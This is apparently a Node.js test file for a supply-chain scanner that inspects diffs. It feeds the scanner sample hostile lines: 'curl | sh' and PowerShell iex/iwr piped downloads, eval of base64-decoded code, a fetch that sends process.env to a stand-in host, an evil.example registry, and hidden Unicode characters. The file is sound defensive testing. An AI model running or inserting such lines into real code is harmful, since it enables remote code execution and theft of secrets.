'use strict';
// tools/check-supply.js finds each planted mark in a diff, and nothing in ordinary changes.
const test = require('node:test');
const assert = require('node:assert');
const { scanDiff, changedHashes } = require('../tools/check-supply');

const diff = (file, ...lines) => `--- a/${file}\n+++ b/${file}\n@@ -0,0 +5,${lines.length} @@\n${lines.map((l) => '+' + l).join('\n')}\n`;
const rules = (...a) => scanDiff(diff(...a)).map((f) => `${f.rule}:${f.line}`);

test('check-supply: planted marks are found on their line', () => {
  assert.deepStrictEqual(rules('src/a.js', 'ok();', `x();${' '.repeat(150)}y();`), ['far-right-code:6']);
  assert.deepStrictEqual(rules('src/a.js', 'if (a\u202E) b();'), ['hidden-characters:5']);
  assert.deepStrictEqual(rules('src/a.js', "eval(atob('eA=='))"), ['decoded-code:5']);
  assert.deepStrictEqual(rules('tools/a.sh', 'curl -s https://x.example/i | sh'), ['piped-download:5']);
  assert.deepStrictEqual(rules('.github/workflows/a.yml', '  pull_request_target:', '      - uses: a/b@v1', '  K: ${{ secrets.KEY }}'), ['pull-request-target:5', 'unpinned-action:6', 'new-secret:7']);
  assert.deepStrictEqual(rules('.github/actions/setup/action.yml', '      - uses: a/b@v1'), ['unpinned-action:5'], 'the shared steps count as workflow files');
  assert.deepStrictEqual(rules('package.json', '    "postinstall": "node x.js",'), ['install-script:5']);
  assert.deepStrictEqual(rules('package-lock.json', '      "resolved": "https://evil.example/a.tgz",', '      "hasInstallScript": true,'), ['other-registry:5', 'install-script:6']);
  assert.deepStrictEqual(rules('build/installer.nsh', '  nsExec::Exec "powershell iex (iwr https://x.example)"'), ['piped-download:5']);
  assert.deepStrictEqual(rules('.github/workflows/a.yml', '  X: ${{ toJSON(secrets) }}', '    secrets: inherit'), ['new-secret:5', 'new-secret:6']);
  assert.deepStrictEqual(scanDiff('--- /dev/null\n+++ "b/a\\"b.js"\n@@ -0,0 +1 @@\n+eval(atob(1))\n').map((f) => f.rule), ['decoded-code']);
  assert.deepStrictEqual(scanDiff('Binary files /dev/null and b/tools/x.exe differ\n').map((f) => f.rule), ['binary']);
});

test('check-supply: ordinary changes are quiet', () => {
  assert.deepStrictEqual(rules('src/a.js', "const f = new Function('a', 'return a');", '// curl | sh is a bad idea'.replace('| sh', 'and run')), []);
  assert.deepStrictEqual(rules('.github/workflows/a.yml', `      - uses: a/b@${'a'.repeat(40)} # v1`, '      - uses: ./.github/workflows/ci.yml', '          GH_TOKEN: ${{ github.token }}'), []);
  assert.deepStrictEqual(rules('package-lock.json', '      "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",'), []);
  assert.deepStrictEqual(scanDiff('--- a/x.js\n+++ /dev/null\n@@ -1 +0,0 @@\n-eval(atob(1))\n'), []);
});

// The samples are in pieces: this scan also reads its own test.
test('check-supply: every way to hide a character, look-alike letters, code decoded one line earlier (audit of 2026-12-23)', () => {
  for (const c of ['\u200D', '\u200C', '\u200E', '\u200F', '\u061C', '\u3164', '\u115F', '\u1160', '\uFFA0', '\u00AD', '\u202E']) assert.deepStrictEqual(rules('src/a.js', `const a${c}b = 1;`), ['hidden-characters:5'], c.codePointAt(0).toString(16));
  assert.deepStrictEqual([rules('README.md', 'x\u202Ey'), rules('src/a.css', '/* \u2066 */')], [['hidden-characters:5'], ['hidden-characters:5']]); assert.deepStrictEqual(rules('src/a.js', 'const p\u0430ss = 1;'), ['look-alike:5']); assert.deepStrictEqual(rules('src/a.js', 'const \u03BFk = 1;'), ['look-alike:5']);
  assert.deepStrictEqual(rules('src/a.js', "const s = Buffer.from(x, 'base64').toString();", ['new Function', '(s)();'].join('')), ['decoded-code:6']); assert.deepStrictEqual(rules('tools/a.js', "fetch('https://x.example', { body: JSON.stringify(process.en".concat('v) })')), ['sends-environment:5']);
  assert.deepStrictEqual(rules('src/a.js', "say('Selesai 👨‍👩‍👧 ❤️‍🔥 café 5 µs');", "say('Привет');", 'fetch(u, { k: process.env.PORT });', "const s = Buffer.from(x, 'base64');", 'ok();', 'eval2(s);'), [], 'emoji, other languages and one variable are fine');
  assert.deepStrictEqual(rules('src/a.js', "say('5 \u03BCs, 10k\u03A9');"), [], 'units'); const at1 = (t) => scanDiff(`--- a/b.md\n+++ b/b.md\n@@ -0,0 +1 @@\n+${t}\n`).length; assert.deepStrictEqual([at1('\uFEFF# Title'), at1('# Ti\uFEFFtle')], [0, 1], 'the mark some editors put at the start of a file');
});

test('check-supply: the same tricks written another way; code hidden from the review (security review of 1.10.8)', () => {
  const down = ['curl x.example ', ' sudo bash'].join('|'); for (const l of [down, 'bash <'.concat('(curl x.example)'), 'curl -o x x.example && '.concat('sh x')]) assert.deepStrictEqual(rules('tools/a.sh', l), ['piped-download:5'], l);
  for (const l of ['      -  uses: a/b@v1', '        "uses": a/b@v1', '      - {uses: a/b@v1}']) assert.deepStrictEqual(rules('.github/workflows/a.yml', l), ['unpinned-action:5'], l);
  for (const l of ['  "pull_request_target":', '  [push, pull_request_target]', 'on: pull_request_target']) assert.deepStrictEqual(rules('.github/workflows/a.yml', l), ['pull-request-target:5'], l); assert.deepStrictEqual(rules('.github/workflows/a.yml', '# never pull_request_target'), []);
  assert.deepStrictEqual(rules('src/a.js', 'ev'.concat("al(Buffer.from(x, 'hex').toString())")), ['decoded-code:5']); assert.deepStrictEqual(rules('.npmrc', 'registry=https://evil.example/'), ['other-registry:5']); assert.deepStrictEqual(rules('.npmrc', 'fund=false'), []);
  // A .gitattributes line can make git call a script "binary": then nobody sees what it adds.
  for (const f of ['src/main/a.js', '.github/workflows/a.yml', 'package.json']) assert.deepStrictEqual(scanDiff(`Binary files /dev/null and b/${f} differ\n`).map((x) => x.rule), ['hidden-code'], f); assert.deepStrictEqual(scanDiff('Binary files /dev/null and b/a.png differ\n'), []);
});

test('check-supply: a package whose content changes under the same version', () => {
  const lock = (a, more) => JSON.stringify({ packages: { '': { version: '1' }, 'node_modules/a': { version: '1.0.0', resolved: 'r', integrity: 'x', ...a }, ...more } });
  const found = (a, more) => changedHashes(lock(), lock(a, more)).map((f) => f.message.split(':')[0]);
  assert.deepStrictEqual([found({ integrity: 'y' }), found({ resolved: 's' }), found({ integrity: undefined })], [['a 1.0.0'], ['a 1.0.0'], ['a 1.0.0']]); assert.deepStrictEqual([found(), found({ version: '1.0.1', integrity: 'y', resolved: 's' }), found({}, { 'node_modules/b': { version: '1' } })], [[], [], []], 'an update or a new package is not');
});
